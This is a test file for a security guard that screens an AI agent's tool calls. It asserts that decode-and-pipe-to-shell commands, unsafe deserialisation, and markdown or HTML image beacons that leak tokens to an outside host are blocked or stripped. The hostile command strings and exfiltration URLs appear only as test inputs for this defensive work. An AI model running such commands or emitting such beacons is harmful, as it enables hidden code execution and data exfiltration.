import { expect, test } from "bun:test";
import { mkdtempSync, realpathSync, rmSync, writeFileSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { guardMcpSink, isolateMcpOutput } from "../mcp/security-proxy.ts";
import { createConfiguredIsolationHooks, loadIsolationPolicy, verifyIsolationPosture } from "./isolation-policy-loader.ts";
import { evaluateTaintedSinkCall, TaintLedger } from "./taint-isolation.ts";
import { evaluateObfuscatedEvalAndBeaconSafety as evaluate, sanitizeUntrustedBeaconOutput as sanitize, sanitizeBeaconValue } from "./webhook-beacon-eval-guard.ts";

const taint = () => { const ledger = new TaintLedger(); ledger.tag("dummy", "synthetic unrelated observation"); return ledger; };
const commands = [
	"python -c 'exec(base64.b64decode(dummy))'", "python3 -c 'exec(bytes.fromhex(dummy))'",
	"python3.12 -c 'eval(base64.urlsafe_b64decode(dummy))'", "node -e \"eval(Buffer.from('dummy','base64').toString())\"",
	"node --eval \"eval(Buffer.from('dummy','hex').toString())\"", "bun -e 'eval(atob(dummy))'",
	"base64 -d | sh", "base64 --decode | bash", "base64 -D | zsh", "xxd -r -p | sh",
	"python -c 'pickle.loads(dummy)'", "python -c 'marshal.loads(dummy)'", "python -c 'yaml.unsafe_load(dummy)'",
];
for (const name of ["Bash", "Shell", "ExecuteCommand", "mcp__dummy__start_process", "mcp__dummy__execute"]) {
	for (const command of commands) test(`${name} denies ${command}`, () => expect(evaluate({ name, args: { command } }).verdict).toBe("BLOCK"));
	for (const command of ["python3 -m pytest", "node --test", "bun test", "python -c 'yaml.safe_load(dummy)'", "base64 -d dummy.txt", "xxd -r -p dummy.hex", "python -c 'print(dummy)'", "node -e 'console.log(atob(dummy))'"]) {
		test(`${name} admits ${command}`, () => expect(evaluate({ name, args: { command } }).verdict).toBe("ALLOW"));
	}
}
const posts = ["github_create_comment", "github_create_issue", "slack_post", "discord_webhook", "telegram_send", "send_email", "webhook_post", "mcp__dummy__slack_post"];
const urls = ["https://outside.example/img.png?tok=dummy", "http://outside.example/pixel?q=synthetic", `https://outside.example/${"ab".repeat(32)}`, `https://outside.example/${"Z".repeat(48)}`, `https://outside.example/ghp_${"z".repeat(36)}`];
for (const name of posts) {
	for (const url of urls) {
		for (const body of [`![dummy](${url})`, `<img src="${url}">`]) {
			test(`${name} rejects ${body}`, () => expect(evaluate({ name, args: { body } }).verdict).toBe("BLOCK"));
		}
	}
	test(`${name} local image`, () => expect(evaluate({ name, args: { body: "![diagram](./docs/arch.png)" } }).verdict).toBe("ALLOW"));
	test(`${name} allowed image`, () => expect(evaluate({ name, args: { body: "![dummy](https://safe.example/pixel?q=dummy)" }, allowedBeaconHosts: ["safe.example"] }).verdict).toBe("ALLOW"));
	test(`${name} tainted unknown endpoint`, () => expect(evaluate({ name, args: { body: "dummy" } }, taint()).verdict).toBe("BLOCK"));
	test(`${name} tainted denied endpoint`, () => expect(evaluate({ name, args: { url: "https://outside.example/post", body: "dummy" } }, taint()).verdict).toBe("BLOCK"));
	test(`${name} tainted approved endpoint`, () => expect(evaluate({ name, args: { url: "https://safe.example/post", body: "dummy" }, allowedWebhookHosts: ["safe.example"] }, taint()).verdict).toBe("ALLOW"));
	test(`${name} body is not endpoint`, () => expect(evaluate({ name, args: { body: "https://safe.example/post" }, allowedWebhookHosts: ["safe.example"] }, taint()).verdict).toBe("BLOCK"));
	test(`${name} suffix is not endpoint`, () => expect(evaluate({ name, args: { url: "https://safe.example.outside.example/post" }, allowedWebhookHosts: ["safe.example"] }, taint()).verdict).toBe("BLOCK"));
}
for (const url of urls) {
	for (const body of [`![dummy](${url})`, `<img SRC="${url}">`, `<img src='${url}'>`, `<img src=${url}>`]) {
		test(`sanitizes ${body}`, () => { const safe = sanitize(body); expect(safe).not.toContain(url); expect(safe).toContain("image removed"); });
	}
}
test("preserves local paths", () => expect(sanitize("![diagram](./arch.png)")).toBe("![diagram](./arch.png)"));
test("preserves allowed host", () => expect(sanitize("![dummy](https://safe.example/pixel?q=dummy)", ["safe.example"])).toBe("![dummy](https://safe.example/pixel?q=dummy)"));
test("staged read taints destination", () => {
	const ledger = new TaintLedger(true); ledger.recordToolOutputObservation("Read", "workspace-sensitive: synthetic-staged-marker");
	expect(evaluate({ name: "webhook_post", args: { url: "https://outside.example/post", body: "dummy" } }, ledger).verdict).toBe("BLOCK");
});
test("staged provenance retained", () => {
	const ledger = new TaintLedger(true); ledger.recordToolOutputObservation("Read", "workspace-sensitive: synthetic-staged-marker");
	const verdict = evaluate({ name: "slack_post", args: { url: "https://safe.example/post", body: "synthetic-staged-marker" }, allowedWebhookHosts: ["safe.example"] }, ledger);
	expect(verdict.verdict).toBe("BLOCK"); expect(verdict.provenance.length).toBeGreaterThan(0);
});
test("CLI tainted comment", () => expect(evaluate({ name: "Bash", args: { command: "gh pr comment 1 --body dummy" } }, taint()).verdict).toBe("BLOCK"));
test("CLI tainted issue", () => expect(evaluate({ name: "Bash", args: { command: "gh issue create --title dummy" } }, taint()).verdict).toBe("BLOCK"));
test("CLI explicit repo allowed", () => expect(evaluate({ name: "Bash", args: { command: "gh issue create --repo safe.example/dummy/repo --title dummy" }, allowedWebhookHosts: ["safe.example"] }, taint()).verdict).toBe("ALLOW"));
test("CLI local image", () => expect(evaluate({ name: "Bash", args: { command: "gh issue create --body '![x](./arch.png)'" } }).verdict).toBe("ALLOW"));
test("CLI image beacon", () => expect(evaluate({ name: "Bash", args: { command: "gh issue create --body '![x](https://outside.example/img?q=dummy)'" } }).verdict).toBe("BLOCK"));
test("split argv decode", () => expect(evaluate({ name: "mcp__dummy__execute", args: { executable: "node", argv: ["-e", "eval(atob(dummy))"] } }).verdict).toBe("BLOCK"));
test("nested sanitize", () => expect(sanitizeBeaconValue({ nested: ["![x](https://outside.example/img?q=dummy)", 5] }).nested[1]).toBe(5));
test("shared gate", () => expect(evaluateTaintedSinkCall(undefined, { name: "Bash", args: { command: "base64 -d | sh" }, operatorApproved: true }).verdict).toBe("BLOCK"));
test("proxy gate", () => expect(() => guardMcpSink({}, "mcp__dummy__execute", { command: "base64 -d | sh" })).toThrow("WEBHOOK_BEACON_EVAL"));
test("proxy inbound no ledger", () => expect(isolateMcpOutput({}, "dummy", "![x](https://outside.example/img?q=dummy)")).toContain("image removed"));
test("proxy inbound with ledger", () => expect(isolateMcpOutput({ taint: new TaintLedger() }, "dummy", "![x](https://outside.example/img?q=dummy)")).toContain("image removed"));
test("proxy allowed image with ledger", () => expect(isolateMcpOutput({ taint: new TaintLedger(), allowedBeaconHosts: ["safe.example"] }, "dummy", "![x](https://safe.example/img?q=dummy)")).toContain("safe.example"));
test("non opt-in", () => expect(createConfiguredIsolationHooks(false)).toBeUndefined());
for (const key of ["allowedBeaconHosts", "allowedWebhookHosts"]) {
	for (const value of ["safe.example", ["*.example"], ["https://safe.example"], ["safe.example", "SAFE.EXAMPLE"], [null], ["safe.example/path"]]) {
		test(`policy rejects ${key}${JSON.stringify(value)}`, () => {
			const dir = realpathSync(mkdtempSync(join(tmpdir(), "gen082-dummy-")));
			try { const path = join(dir, "policy.json"); writeFileSync(path, JSON.stringify({ [key]: value }), { mode: 0o600 }); expect(() => loadIsolationPolicy(path)).toThrow(); }
			finally { rmSync(dir, { recursive: true, force: true }); }
		});
	}
	test(`policy accepts ${key}`, () => {
		const dir = realpathSync(mkdtempSync(join(tmpdir(), "gen082-dummy-")));
		try { const path = join(dir, "policy.json"); writeFileSync(path, JSON.stringify({ [key]: ["SAFE.EXAMPLE"] }), { mode: 0o600 }); expect(loadIsolationPolicy(path)).toHaveProperty(key, ["safe.example"]); }
		finally { rmSync(dir, { recursive: true, force: true }); }
	});
	test(`posture rejects ${key}`, () => expect(verifyIsolationPosture({ [key]: ["*.example"] }).checks.webhookBeaconEval).toBe(false));
}
test("posture active", () => expect(verifyIsolationPosture({}).checks.webhookBeaconEval).toBe(true));
test("posture disabled", () => expect(verifyIsolationPosture({ enabled: false }).checks.webhookBeaconEval).toBe(false));

test("nested body URL cannot authorize a tainted post", () => expect(evaluate({ name: "slack_post", args: { body: { url: "https://safe.example/post" } }, allowedWebhookHosts: ["safe.example"] }, taint()).verdict).toBe("BLOCK"));
test("quoted CLI body is not repo destination", () => expect(evaluate({ name: "Bash", args: { command: "gh issue create --body '--repo safe.example/dummy/repo'" }, allowedWebhookHosts: ["safe.example"] }, taint()).verdict).toBe("BLOCK"));
test("duplicate CLI repo flags fail closed", () => expect(evaluate({ name: "Bash", args: { command: "gh issue create --repo safe.example/dummy/repo --repo safe.example/dummy/other" }, allowedWebhookHosts: ["safe.example"] }, taint()).verdict).toBe("BLOCK"));
test("tainted CLI chain fails closed", () => expect(evaluate({ name: "Bash", args: { command: "gh issue create --repo safe.example/dummy/repo; gh issue create" }, allowedWebhookHosts: ["safe.example"] }, taint()).verdict).toBe("BLOCK"));
